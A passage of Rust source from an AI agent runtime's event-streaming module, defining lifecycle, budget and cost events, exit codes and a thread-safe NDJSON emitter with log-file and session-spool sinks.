        #[serde(skip_serializing_if = "Vec::is_empty", default)]
        skills: Vec<SkillEntry>,
        /// Load summaries for the instruction layers.
        #[serde(skip_serializing_if = "Vec::is_empty", default)]
        instructions: Vec<InstructionLayer>,
        mcp_server_count: usize,
        /// chela#65: names of the connectors this session was configured to use (memory ones
        /// included), sorted. Configured, not connected: a server that fails to start is still
        /// listed, while `mcp_server_count` counts only the started ones. Names only: no
        /// transport, command, URL, env, token or path.
        #[serde(skip_serializing_if = "Vec::is_empty", default)]
        mcp_servers: Vec<String>,
        /// chela#65: configured connectors left out of `mcp_servers` (unsafe name, or over the cap).
        #[serde(skip_serializing_if = "no_unlisted", default)]
        mcp_servers_unlisted: usize,
        /// chela#750: the parent's `agent` tool_use id when this process is a subagent.
        #[serde(skip_serializing_if = "Option::is_none")]
        parent_call_id: Option<String>,
        /// chela#1013: `input_received` / `input_taken` follow (absent when off).
        #[serde(skip_serializing_if = "std::ops::Not::not")]
        input_events: bool,
        /// chela#466, chela#480: `agents`, `policy` and `confinement_active`, as top-level keys.
        #[serde(flatten)]
        facts: StartFacts,
    },
    /// chela#750: the `agent` tool started a subagent process.
    SpawnDecision {
        attempt_id: String,
        source: String,
        chosen: String,
        reason: String,
        downgraded_to: String,
    },
    SubagentStart {
        call_id: String,
        subagent_type: String,
        model: String,
        child_agent_id: String,
    },
    /// chela#65 item 8b: a running helper's counts, at most one per 2 s per helper and
    /// never after `subagent_end`. `state`: running. `last_tool_kind`: read | search |
    /// edit | command | web | connector | other. Never a tool name, argument or path.
    SubagentProgress {
        call_id: String,
        state: String,
        tools: usize,
        last_tool_kind: String,
        elapsed_secs: f64,
    },
    /// chela#750: the subagent ended. `status`: ok | error | timeout | interrupted.
    SubagentEnd {
        call_id: String,
        status: String,
        duration_secs: f64,
        #[serde(skip_serializing_if = "Option::is_none")]
        cost_usd: Option<f64>,
        #[serde(skip_serializing_if = "Option::is_none")]
        child_log: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        reason: Option<String>,
    },
    /// Emitted once per chela process, just before exit (chela#280).
    ProcessEnd {
        tasks_completed: u32,
        /// chela#869: absent when the process made calls and none could be priced — unknown,
        /// never 0. Partial (priced calls only) when `usage` counts unpriced or missing calls.
        #[serde(skip_serializing_if = "Option::is_none")]
        total_cost_usd: Option<f64>,
        duration_secs: f64,
        exit_code: i32,
        /// chela#651 P1a / chela#827 PR-A: why the session ended when it was
        /// not a user `end`. Absent on ordinary exits.
        #[serde(skip_serializing_if = "Option::is_none")]
        reason: Option<EndReason>,
        /// chela#758: every `provider_usage` of the process (absent with none).
        #[serde(skip_serializing_if = "Option::is_none")]
        usage: Option<UsageTotals>,
    },
    /// Emitted once per user prompt — the task-level lifecycle boundary (chela#280).
    /// In interactive mode, multiple TaskStart/TaskEnd pairs occur within one process.
    /// In `--session-dir` mode it is emitted once per prompt that reaches a turn, right
    /// before that prompt's first `turn_start`, with NO `task_end`; `task_number` is per
    /// session there, so a new `task_start` marks a new prompt (chela#417).
    /// Prompt is captured HERE (not in TurnStart, which fires per API iteration).
    TaskStart {
        task_number: u32,
        /// User prompt, truncated at 10K chars. Only present when `CHELA_LOG_PROMPTS=1`
        /// (opt-in privacy gate, chela#280 R1#6).
        #[serde(skip_serializing_if = "Option::is_none")]
        prompt: Option<String>,
        #[serde(skip_serializing_if = "std::ops::Not::not")]
        prompt_truncated: bool,
        /// chela#758: the resolved model id the task starts on (after alias resolution).
        #[serde(skip_serializing_if = "Option::is_none")]
        model: Option<String>,
        /// chela#999 PR-1: what started a `--proactive` wake turn (`timer`,
        /// `background_done`, `mail`, or those present joined with `+`). Absent on human turns.
        #[serde(skip_serializing_if = "Option::is_none")]
        wake_source: Option<String>,
    },
    /// chela#999 PR-1: a STOP file blocked a `--proactive` wake. `hard` also
    /// cancelled running children. Once per STOP period.
    #[serde(rename = "killed_by_switch")]
    ProactiveStop {
        hard: bool,
        path: String,
    },
    /// chela#999 PR-4: the session goal reached `done`; `diff_lines` = lines added + deleted
    /// since the goal's base commit, `null` when unknown.
    GoalDone {
        diff_lines: Option<u64>,
    },
    /// chela#999 PR-4: a wake was held by the goal gate; once per change of reason.
    #[serde(rename = "goal_wake_held")]
    GoalHeld {
        reason: String,
    },
    /// chela#999 PR-2: one wake or child start was charged to the session budget, before
    /// it started. A wake has no `call_id`.
    BudgetCharge {
        #[serde(skip_serializing_if = "Option::is_none")]
        call_id: Option<String>,
        kind: String,
        spent: u32,
        max: u32,
    },
    /// chela#999 PR-2: the session budget closed; logged once per session.
    BudgetExhausted {
        reason: String,
    },
    /// chela#999 PR-3: `--proactive-raise-limits` widened a stored budget on resume.
    BudgetRaised {
        from: BudgetLimits,
        to: BudgetLimits,
    },
    /// chela#1338: a budget ledger write failed; once per unsaved condition. `pending`: the
    /// stored spend may still be behind (a resume may undercount); false when a later write
    /// caught it up. `reason` is scrubbed and one line.
    BudgetUnsaved {
        reason: String,
        pending: bool,
    },
    /// Emitted after turn completion, before runtime.reset() in interactive mode (chela#280).
    TaskEnd {
        task_number: u32,
        turns: u32,
        /// chela#869: absent when unknown, as `total_cost_usd` on `ProcessEnd`.
        #[serde(skip_serializing_if = "Option::is_none")]
        cost_usd: Option<f64>,
        duration_secs: f64,
        #[serde(skip_serializing_if = "Option::is_none")]
        exit_reason: Option<String>,
        /// chela#758: the task's `provider_usage` sums (absent with none).
        #[serde(skip_serializing_if = "Option::is_none")]
        usage: Option<UsageTotals>,
    },
}

/// chela#1074: the limits of a proactive budget on the wire; an absent cap is omitted.
#[derive(Debug, Clone, Copy, PartialEq, Serialize)]
pub struct BudgetLimits {
    pub max_wakes: u32,
    pub max_spawns: u32,
    pub max_forks: u32,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub max_usd: Option<f64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub max_tokens: Option<u64>,
}

/// chela#758: summed `provider_usage` counts for one turn, task or process.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize)]
pub struct UsageTotals {
    pub input_tokens: u64,
    pub output_tokens: u64,
    pub cache_creation_input_tokens: u64,
    pub cache_read_input_tokens: u64,
    /// Provider responses summed, `usage_missing_calls` included.
    pub calls: u32,
    /// Responses without a usage block: when > 0 the token sums are a lower bound.
    pub usage_missing_calls: u32,
    /// Counted responses whose model has no pricing: their spend is not in any cost.
    #[serde(skip_serializing_if = "is_zero")]
    pub unpriced_calls: u32,
}

fn is_zero(n: &u32) -> bool {
    *n == 0
}

impl UsageTotals {
    /// Adds one response's `[input, output, cache_creation, cache_read]`; `None` is a
    /// response that carried no usage block.
    pub fn add(&mut self, tokens: Option<[u32; 4]>) {
        self.calls = self.calls.saturating_add(1);
        let Some([input, output, creation, read]) = tokens else {
            self.usage_missing_calls = self.usage_missing_calls.saturating_add(1);
            return;
        };
        self.input_tokens += u64::from(input);
        self.output_tokens += u64::from(output);
        self.cache_creation_input_tokens += u64::from(creation);
        self.cache_read_input_tokens += u64::from(read);
    }

    /// `None` when no call was summed: a turn without a provider call has no `usage`.
    #[must_use]
    pub fn nonempty(self) -> Option<Self> {
        (self.calls > 0).then_some(self)
    }

    /// Calls whose spend is in the cost figure: counted and priced.
    #[must_use]
    pub fn priced_calls(self) -> u32 {
        self.calls
            .saturating_sub(self.usage_missing_calls)
            .saturating_sub(self.unpriced_calls)
    }

    /// chela#869: the cost a close may log — `None` (unknown) when calls were summed and none
    /// could be priced, so an unpriced close is never written as a free one.
    #[must_use]
    pub fn known_cost(self, usd: f64) -> Option<f64> {
        (self.calls == 0 || self.priced_calls() > 0).then_some(usd)
    }

    /// chela#869: a logged cost covers priced calls only — some spend is not in it.
    #[must_use]
    pub fn is_partial(self) -> bool {
        self.unpriced_calls > 0 || self.usage_missing_calls > 0
    }
}

/// chela#869: the one cost label — `n/a` when nothing could be priced, `$X + n/a` when some
/// spend is not in the figure, `$X` when it is exact.
#[must_use]
pub fn cost_label(cost: Option<f64>, partial: bool) -> String {
    match cost {
        None => "n/a".to_string(),
        Some(c) if partial => format!("${c:.2} + n/a"),
        Some(c) => format!("${c:.2}"),
    }
}

/// chela#869: a running total over closed turns. An unknown or partial close makes the
/// total partial, so it never reads as exact once some spend is missing from it.
#[derive(Clone, Copy, Debug, Default, PartialEq)]
pub struct CostTally {
    pub usd: f64,
    /// Some close added priced spend.
    pub priced: bool,
    /// Some close's spend is not in `usd`.
    pub partial: bool,
}

impl CostTally {
    /// Adds one close's `(cost, usage)` pair as its event logs it.
    pub fn add(&mut self, cost: Option<f64>, usage: Option<&UsageTotals>) {
        if let Some(c) = cost {
            self.usd += c;
            // R3: a close with no usage (an old log) prices a call only above zero.
            self.priced |= usage.map_or(c > 0.0, |u| u.priced_calls() > 0);
        }
        self.partial |= usage.is_some_and(|u| cost.is_none() || u.is_partial());
    }

    /// `None` when spend is missing and none was priced.
    #[must_use]
    pub fn known(&self) -> Option<f64> {
        (self.priced || !self.partial).then_some(self.usd)
    }

    #[must_use]
    pub fn label(&self) -> String {
        cost_label(self.known(), self.partial)
    }
}

impl Event {
    /// The wire `type` tag, matching this enum's `#[serde(rename_all = "snake_case")]`.
    /// Used to name the event in the event-log circuit breaker's one-time error message
    /// (chela#181 review, PR #184) — a bare `{error}` did not say WHICH write failed.
    fn type_name(&self) -> &'static str {
        match self {
            Self::TurnStart { .. } => "turn_start",
            Self::ToolCall { .. } => "tool_call",
            Self::ToolResult { .. } => "tool_result",
            Self::PolicyBlock { .. } => "policy_block",
            Self::PolicyEvaluated { .. } => "policy_evaluated",
            Self::PolicyOverride { .. } => "policy_override",
            Self::Message { .. } => "message",
            Self::MessageDelta { .. } => "message_delta",
            Self::ToolProgress { .. } => "tool_progress",
            Self::MessageDeltaReset { .. } => "message_delta_reset",
            Self::Heartbeat { .. } => "heartbeat",
            Self::TurnEnd { .. } => "turn_end",
            Self::ProviderUsage { .. } => "provider_usage",
            Self::Error { .. } => "error",
            Self::Compact { .. } => "compact",
            Self::CompactNotice { .. } => "compact_notice",
            Self::ProcessStart { .. } => "process_start",
            Self::SpawnDecision { .. } => "spawn_decision",
            Self::SubagentStart { .. } => "subagent_start",
            Self::SubagentProgress { .. } => "subagent_progress",
            Self::SubagentEnd { .. } => "subagent_end",
            Self::ProcessEnd { .. } => "process_end",
            Self::TaskStart { .. } => "task_start",
            Self::ProactiveStop { .. } => "killed_by_switch",
            Self::GoalDone { .. } => "goal_done",
            Self::GoalHeld { .. } => "goal_wake_held",
            Self::BudgetCharge { .. } => "budget_charge",
            Self::BudgetExhausted { .. } => "budget_exhausted",
            Self::BudgetRaised { .. } => "budget_raised",
            Self::BudgetUnsaved { .. } => "budget_unsaved",
            Self::TaskEnd { .. } => "task_end",
            Self::PhaseChange { .. } => "phase_change",
            Self::ApprovalRequest { .. } => "approval_request",
            Self::ApprovalCancelled { .. } => "approval_cancelled",
            Self::UserShellResult { .. } => "user_shell_result",
            Self::ReadFileResult { .. } => "read_file_result",
            Self::SessionNote { .. } => "session_note",
            Self::SkillLoaded { .. } => "skill_loaded",
            Self::CommandReply { .. } => "command_reply",
            Self::TurnFiles { .. } => "turn_files",
            Self::PlanProposed { .. } => "plan_proposed",
            Self::PlanResolved { .. } => "plan_resolved",
            Self::PlanProgress { .. } => "plan_progress",
            Self::PlanStepStatus { .. } => "plan_step_status",
            Self::TurnRetry { .. } => "turn_retry",
            Self::ModelSwitch { .. } => "model_switch",
            Self::ModelSwitchResult { .. } => "model_switch_result",
            Self::InputAck { .. } => "input_ack",
            Self::InputReceived { .. } => "input_received",
            Self::InputTaken { .. } => "input_taken",
            Self::SteerApplied { .. } => "steer_applied",
            Self::GoalState { .. } => "goal_state",
            Self::BgState { .. } => "bg_state",
            Self::BgStopped { .. } => "bg_stopped",
            Self::InterruptPending { .. } => "interrupt_pending",
            Self::AttachChanged { .. } => "attach_changed",
            Self::InputRejected { .. } => "input_rejected",
            Self::AttachRejected { .. } => "attach_rejected",
            Self::Plan { .. } => "plan",
        }
    }
}

/// Process exit codes, per design §7.
///
/// `PolicyBlock = 2` arrived with M1a's policy engine substrate (chela-policy) and is wired
/// as a real process outcome as of M1b (chela#103/chela#24): `crates/chela/src/main.rs`
/// returns it for a terminal L1 capability denial (`chela_kernel::RuntimeError::policy_id()`
/// is `Some`) and nothing else — a per-invocation L2 denial stays an `is_error` tool_result
/// and the turn continues, so it never reaches this code.
///
/// `ContextExhausted = 4` arrived with M3 (chela#108) and is reachable. The loop compacts
/// when the token budget says the context is full, and returns `TurnEnd::ContextExhausted`
/// on either of two conditions: the compacted session is still over its local size target,
/// or the window is nearly gone and compaction freed nothing at all. The second covers the
/// case where the provider's count and the local estimate disagree, so the session looks
/// small while the context is full. It was deliberately absent until M3, on the rule this
/// comment has carried throughout — a code defined but never produced is a claim of support
/// that does not exist.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ExitCode {
    Clean = 0,
    TaskFailed = 1,
    PolicyBlock = 2,
    ProviderAuth = 3,
    ContextExhausted = 4,
    Migrated = 5,
    /// Phase 2b: run-level budget exhausted (--run-budget).
    Budget = 6,
    Blocked = 7,
    Internal = 10,
    Stopped = 8,
    MaxWall = 9,
    /// chela#166 (155.1): the work finished and the AC passed, but the delegation callback's
    /// reply was NOT delivered (reply file refused or not written). Replaces a clean 0 only.
    ReplyUndelivered = 11,
    /// Ended by Ctrl-C (128 + SIGINT).
    Interrupted = 130,
}

impl ExitCode {
    #[must_use]
    pub fn code(self) -> i32 {
        self as i32
    }
}

/// The two sinks a [`StreamEmitter`] may write to, behind one lock.
///
/// A single mutex wraps both `stdout` and `log_file` — not one lock each — so the
/// heartbeat thread and the main turn thread can never interleave such that stdout and
/// the log file disagree on event order (chela#181, peer-review round 2).
struct EmitterInner {
    stdout: Box<dyn Write + Send>,
    /// Optional tee target. `None` when `CHELA_EVENT_LOG` is unset — the ordinary case —
    /// so a disabled log costs one `Option` check per emit, no file I/O.
    log_file: Option<BufWriter<File>>,
    /// Agent identity for event envelope injection (chela#280).
    agent_id: String,
    /// chela#651 P1a: the next `seq`, assigned INSIDE this struct's lock so seq
    /// order equals file/stdout order even with the concurrent heartbeat
    /// thread (plan "Event sequence numbers"). Starts at 0.
    seq: u64,
    /// chela#651 P1a: the AUTHORITATIVE session-dir spool. `None` in every
    /// non-session mode (stdout mode unchanged). A write error here is fatal
    /// and fail-closed: [`StreamEmitter::emit`] returns it and
    /// [`StreamEmitter::spool_failed`] latches, so the supervisor stops
    /// consuming input, emits no later `turn_end`, and exits 10.
    spool: Option<session_spool::session::SessionSpool>,
    /// chela#678: while `Some`, every event except `ProcessStart` is queued here
    /// WITHOUT a seq. The `ProcessStart` that ends the hold is written first and
    /// the queue right after it, in order — so seq 0 is `process_start` by
    /// ORDERING, never by renumbering. `None` outside framed-session startup.
    held: Option<Vec<Event>>,
}

/// The `[code] message` of the last fatal `error` event any emitter in this process sent
/// (chela#626). Startup fails before a caller holds the emitter, and a text-mode emitter is
/// log-only, so this is where the cause can still be read and shown on stderr.
static LAST_FATAL: Mutex<Option<String>> = Mutex::new(None);

/// What [`LAST_FATAL`] records for `event`: `[code] message` for a FATAL error, else nothing
/// — a non-fatal error (e.g. an MCP server that failed to start) never masks the real cause.
fn fatal_line(event: &Event) -> Option<String> {
    match event {
        Event::Error {
            code,
            fatal: true,
            message,
            ..
        } => Some(format!("[{code}] {message}")),
        _ => None,
    }
}

/// chela#1295: an `error` event's `code` and `message` as every sink may carry them —
/// credential shapes masked, one control/bidi-free line ([`scrub::scrub_one_line`], the
/// text-mode `render_error` path). Every other event passes through untouched.
fn wire_safe(event: &Event) -> std::borrow::Cow<'_, Event> {
    match event {
        Event::Error {
            code,
            fatal,
            message,
            class,
        } => std::borrow::Cow::Owned(Event::Error {
            code: scrub::scrub_one_line(code),
            fatal: *fatal,
            message: scrub::scrub_one_line(message),
            class: class.clone(),
        }),
        // chela#34: a second scrub of each plan title (idempotent defence in depth).
        Event::Plan {
            schema,
            revision,
            task,
            turn,
            steps,
            truncated,
            replay,
        } => std::borrow::Cow::Owned(Event::Plan {
            schema: *schema,
            revision: *revision,
            task: *task,
            turn: *turn,
            steps: steps
                .iter()
                .map(|s| plan_snapshot::PlanStepWire {
                    id: s.id.clone(),
                    title: scrub::scrub_one_line(&s.title),
                    status: s.status,
                })
                .collect(),
            truncated: *truncated,
            replay: *replay,
        }),
        _ => std::borrow::Cow::Borrowed(event),
    }
}

/// See [`LAST_FATAL`]; `None` until a fatal error has been emitted.
#[must_use]
pub fn last_fatal_error() -> Option<String> {
    LAST_FATAL
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
        .clone()
}

/// Pass `code` through after `build_runtime` returned it. In text mode the emitter is
/// log-only, so a startup FAILURE would otherwise exit silently: name its cause on stderr.
/// In stream-json every `fail()` path already emitted that cause as an `error` event on
/// stdout (or, if that delivery failed, `emit_lossy` said so on stderr), so nothing is printed. `Clean` is not a failure (`--sessions` lists and stops
/// through the same channel) and prints nothing either.
#[must_use]
pub fn startup_failed(code: ExitCode, text_mode: bool) -> ExitCode {
    if text_mode && code != ExitCode::Clean {
        let cause = last_fatal_error().unwrap_or_else(|| "no error event was recorded".into());
        let cause = scrub::final_mask(&cause);
        crate::feprintln!("❌ startup failed (exit code {}): {cause}", code.code());
    }
    code
}

/// Serialises events as newline-delimited JSON to a shared sink, with an optional
/// second sink (a JSONL log file) tee'd alongside it.
///
/// Cloneable and thread-safe so the heartbeat thread and the main turn can write to the
/// same stdout (and log file) without interleaving a partial line.
#[derive(Clone)]
pub struct StreamEmitter {
    inner: Arc<Mutex<EmitterInner>>,
    /// Set when any *stdout* emit failed for a reason other than the consumer going away.
    ///
    /// Exists because `emit_lossy` used to discard the `Result` while the caller derived its
    /// exit code purely from the logical outcome — so a genuinely completed turn could exit 0
    /// with the consumer's stdout never having received `turn_end`. For a binary whose entire
    /// contract is NDJSON on stdout, exit 0 has to mean the stream was DELIVERED, not that the
    /// turn logically succeeded.
    ///
    /// A log-file write failure never sets this flag — the log is best-effort observability,
    /// not the delivery contract (chela#181).
    delivery_failed: Arc<AtomicBool>,
    /// chela#651 P1a: latched on the first event-spool write failure. The
    /// supervisor polls this after every emit-bearing operation and takes the
    /// fail-closed terminal path (exit 10) — it never relies on a later write
    /// succeeding.
    spool_failed: Arc<AtomicBool>,
    /// chela#651 P1a: last assigned seq, readable without the emitter lock
    /// (the `input_rejected` aggregate cites it as `since_seq`).
    last_seq: Arc<std::sync::atomic::AtomicU64>,
    /// Set on the FIRST failed write/flush to the log file. Once set, `emit` skips even
    /// attempting the log write on every later call — a circuit breaker so a log file that
    /// goes bad mid-run (disk full, permissions changed underneath it) does not spam stderr
    /// once per event for the rest of the session (review finding, chela#181 PR #184).
    /// Independent of `delivery_failed`: a broken log file is still not a delivery failure —
    /// see that field's doc.
    log_failed: Arc<AtomicBool>,
    strict: Arc<Mutex<StrictDelivery>>,
    /// chela#34: revision and latest snapshot of the `plan` event.
    plan: Arc<Mutex<plan_snapshot::PlanState>>,
}

/// The heartbeat's context percent from the raw gauge. The gauge holds the percent plus one;
/// 0 means no turn has reported yet.
fn heartbeat_pct(raw: u8) -> Option<u8> {
    raw.checked_sub(1)
}

impl StreamEmitter {
    fn lock_strict(&self) -> std::sync::MutexGuard<'_, StrictDelivery> {
        self.strict.lock().unwrap_or_else(|poison| {
            let strict = poison.into_inner();
            self.record_poison(if strict.sealed {
                None
            } else {
                strict.recorder.as_deref()
            });
            self.strict.clear_poison();
            strict
        })
    }

    fn lock_strict_inner(
        &self,
        recorder: Option<&dyn FailureRecorder>,
    ) -> std::sync::MutexGuard<'_, EmitterInner> {
        self.inner.lock().unwrap_or_else(|poison| {
            let inner = poison.into_inner();
            self.record_poison(recorder);
            self.inner.clear_poison();
            inner
        })
    }

    fn record_poison(&self, recorder: Option<&dyn FailureRecorder>) {
        if let Some(recorder) = recorder {
            recorder.record(DeliveryFailure::Write);
        } else {
            self.delivery_failed.store(true, Ordering::Relaxed);
        }
    }

    /// Configure strict ownership before starting producers. Spool and held
    /// emitters use a different delivery protocol and cannot be upgraded.
    pub fn with_strict_delivery(self, recorder: Arc<dyn FailureRecorder>) -> io::Result<Self> {
        let inner = self.lock_strict_inner(Some(recorder.as_ref()));
        if inner.spool.is_some() || inner.held.is_some() {
            return Err(io::Error::new(
                io::ErrorKind::InvalidInput,
                "strict delivery does not support spool or held emitters",
            ));
        }
        self.lock_strict().recorder = Some(recorder);
        drop(inner);
        Ok(self)
    }

    /// Construct a strict emitter with an explicit authoritative sink and tee.
    pub fn strict_with_log(
        sink: Box<dyn Write + Send>,
        log: File,
        agent_id: &str,
        recorder: Arc<dyn FailureRecorder>,
    ) -> Self {
        let emitter = Self::new(sink, agent_id);
        emitter.lock_strict().recorder = Some(recorder.clone());
        emitter.lock_strict_inner(Some(recorder.as_ref())).log_file = Some(BufWriter::new(log));
        emitter
    }

    /// Refuse new producer writes. The caller then joins existing producers.
    pub fn seal(&self) {
        self.lock_strict().sealed = true;
    }
    #[must_use]
    pub fn new(sink: Box<dyn Write + Send>, agent_id: &str) -> Self {
        Self {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: sink,
                log_file: None,
                agent_id: agent_id.to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(false)),
            strict: Arc::default(),
        }
    }

    #[must_use]
    pub fn stdout(agent_id: &str) -> Self {
        Self::new(Box::new(io::stdout()), agent_id)
    }

    /// Like [`Self::stdout`], but also tees every emitted event into `path` as a JSONL
    /// log file (chela#181). `path`'s parent directories are created if missing; the file
    /// itself is created (truncated), not appended — each run gets a fresh file, so the
    /// caller is expected to pass a timestamp-unique path.
    ///
    /// A failure to write or flush the log file afterwards is reported to stderr and does
    /// NOT affect [`Self::delivery_failed`] or the `Result` of `emit` — see [`EmitterInner`].
    ///
    /// # Errors
    /// Returns the I/O error from creating the parent directory or the log file itself.
    /// This constructor-time failure is the one case that IS propagated: if the operator
    /// asked for a log and the path cannot even be created, that is worth failing loudly
    /// at startup rather than silently degrading into "logging never worked this run".
    pub fn with_log_file(path: &Path, agent_id: &str) -> io::Result<Self> {
        if let Some(parent) = path.parent() {
            create_log_dir(parent)?;
        }
        let file = create_log_file(path)?;
        Ok(Self {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(io::stdout()),
                log_file: Some(BufWriter::new(file)),
                agent_id: agent_id.to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(false)),
            strict: Arc::default(),
        })
    }

    /// Like [`Self::stdout_or_logged`], but the stdout sink is `io::sink()` — no JSON
    /// goes to stdout. Used when `--output-format text` is active: the text renderer owns
    /// stdout, and the emitter writes only to the optional JSONL log file (chela#226).
    ///
    /// `delivery_failed` semantics change: in log-only mode, stdout delivery is N/A
    /// (the sink is /dev/null). Only log-file delivery matters. The text renderer has
    /// its own stdout error handling.
    #[must_use]
    pub fn log_only(path: Option<&Path>, agent_id: &str) -> Self {
        let log_file = path.and_then(|p| {
            if let Some(parent) = p.parent() {
                if let Err(e) = create_log_dir(parent) {
                    crate::feprintln!(
                        "chela: could not create event log dir {}: {e}; log disabled",
                        parent.display()
                    );
                    return None;
                }
            }
            match create_log_file(p) {
                Ok(file) => Some(BufWriter::new(file)),
                Err(e) => {
                    crate::feprintln!(
                        "chela: could not open event log {}: {e}; log disabled",
                        p.display()
                    );
                    None
                }
            }
        });
        let log_failed = path.is_some() && log_file.is_none();
        Self {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(io::sink()),
                log_file,
                agent_id: agent_id.to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(log_failed)),
            strict: Arc::default(),
        }
    }

    /// `stdout()` when `path` is `None`; otherwise `with_log_file(path)`, degraded to
    /// `stdout()` with a stderr warning if that fails. The CLI entrypoint's single
    /// constructor call for an optional log path (chela#181) — a log is observability, so
    /// its own open failure must not be able to fail the caller.
    #[must_use]
    pub fn stdout_or_logged(path: Option<&Path>, agent_id: &str) -> Self {
        let Some(path) = path else {
            return Self::stdout(agent_id);
        };
        Self::with_log_file(path, agent_id).unwrap_or_else(|error| {
            crate::feprintln!(
                "chela: could not open event log {}: {error}; continuing with stdout only",
                path.display()
            );
            let fallback = Self::stdout(agent_id);
            fallback.log_failed.store(true, Ordering::Relaxed);
            fallback
        })
    }

    /// chela#651 P1a: session-dir mode over a dir THIS call creates —
    /// `events.ndjson` is the AUTHORITATIVE sink (stdout unused), seq is
    /// assigned under the lock, and the first spool write error latches
    /// [`Self::spool_failed`]: that emit and every later one returns `Err`
    /// and writes nothing (fail-closed; the supervisor exits 10).
    ///
    /// # Errors
    /// Session-dir validation or spool creation failure, naming the rule.
    pub fn session_spool(
        dir: &Path,
        chela_home: Option<&Path>,
        agent_id: &str,
    ) -> io::Result<Self> {
        let spool = session_spool::session::SessionSpool::open(dir, chela_home)?;
        Ok(Self::over_spool(spool, agent_id))
    }

    /// chela#651 P1a: the same authoritative-spool emitter over an
    /// ALREADY-CREATED session dir (the detach child, which created the dir
    /// before its readiness `ok`), via [`SessionSpool::open_existing`].
    ///
    /// # Errors
    /// Any identity-check failure of the existing dir.
    pub fn session_spool_existing(
        dir: &Path,
        chela_home: Option<&Path>,
        agent_id: &str,
    ) -> io::Result<Self> {
        let spool = session_spool::session::SessionSpool::open_existing(dir, chela_home)?;
        Ok(Self::over_spool(spool, agent_id))
    }

    fn over_spool(spool: session_spool::session::SessionSpool, agent_id: &str) -> Self {
        Self {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(io::sink()),
                log_file: None,
                agent_id: agent_id.to_string(),
                seq: 0,
                spool: Some(spool),
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(false)),
            strict: Arc::default(),
        }
    }

    /// The last seq assigned (readable without the lock; for
    /// `input_rejected`'s `since_seq`).
    #[must_use]
    pub fn last_seq(&self) -> u64 {
        self.last_seq.load(Ordering::Relaxed)
    }

    /// True once an event-spool write failed — the supervisor's fail-closed
    /// signal (exit 10; see [`Self::session_spool`]).
    #[must_use]
    pub fn spool_failed(&self) -> bool {
        self.spool_failed.load(Ordering::SeqCst)
    }

    /// chela#651 P1a: in session-dir mode, run `hook` once when the spool
    /// latch trips (see [`session_spool::session::SessionSpool::set_failure_hook`]
    /// for the lock-free requirement). No-op without a spool.
    pub fn set_spool_failure_hook(&self, hook: Box<dyn Fn() + Send + Sync>) {
        let mut inner = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if let Some(spool) = inner.spool.as_mut() {
            spool.set_failure_hook(hook);
        }
    }

    /// The session dir, when in session mode (for `pid`/`status` writes).
    #[must_use]
    pub fn session_dir(&self) -> Option<std::path::PathBuf> {
        let inner = self
            .inner
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        inner
            .spool
            .as_ref()
            .map(session_spool::session::SessionSpool::dir)
            .map(std::path::Path::to_path_buf)
    }

    /// Write one event as a single line and flush, to stdout and (if configured and not
    /// yet tripped — see [`Self::log_failed`]) the log file.
    ///
    /// # Errors
    /// Returns the underlying stdout I/O error. Flushing per line is required, not an
    /// optimisation choice: a consumer tailing the stream to detect a stall cannot
    /// distinguish "no events yet" from "events buffered in our process". The log file,
    /// if present, is written and flushed under the same lock (preserving total order
    /// with stdout) but its errors are swallowed to stderr rather than returned — see
    /// [`Self::with_log_file`].
    pub fn emit(&self, event: &Event) -> io::Result<()> {
        self.emit_inner(event, false, None)
    }

    /// Deliver an admission decision to every configured event sink.
    ///
    /// # Errors
    /// A failed write or flush (including a tripped log breaker), or a held or sealed stream.
    pub fn emit_required(&self, event: &Event) -> io::Result<()> {
        self.emit_inner(event, true, None)
    }

    /// Best-effort progress for a tap that may have closed while its worker waited.
    /// The check is under the writer lock, not under the tap's bounded drop wait.
    pub fn emit_open_progress(&self, event: &Event, closed: &AtomicBool) {
        debug_assert!(matches!(event, Event::ToolProgress { .. }));
        self.account_lossy(self.emit_inner(event, false, Some(closed)));
    }

    fn emit_inner(
        &self,
        event: &Event,
        required: bool,
        closed: Option<&AtomicBool>,
    ) -> io::Result<()> {
        // chela#1295: first, so the strict branch, the fatal cause and the hold queue all
        // see the scrubbed event.
        let safe = wire_safe(event);
        let event: &Event = &safe;
        self.plan_observe(event);
        let stamped = self.plan_stamp(event);
        let event: &Event = &stamped;
        let recorder = {
            let strict = self.lock_strict();
            if strict.sealed {
                return Err(io::Error::other("strict emitter sealed"));
            }
            strict.recorder.clone()
        };
        if let Some(recorder) = recorder {
            let mut inner = self.lock_strict_inner(Some(recorder.as_ref()));
            if closed.is_some_and(|closed| closed.load(Ordering::Acquire)) {
                return Ok(());
            }
            {
                let strict = self.lock_strict();
                if strict.signal_closed {
                    return Ok(());
                }
            }
            let written = (|| {
                let line = self
                    .encode(&mut inner, event)
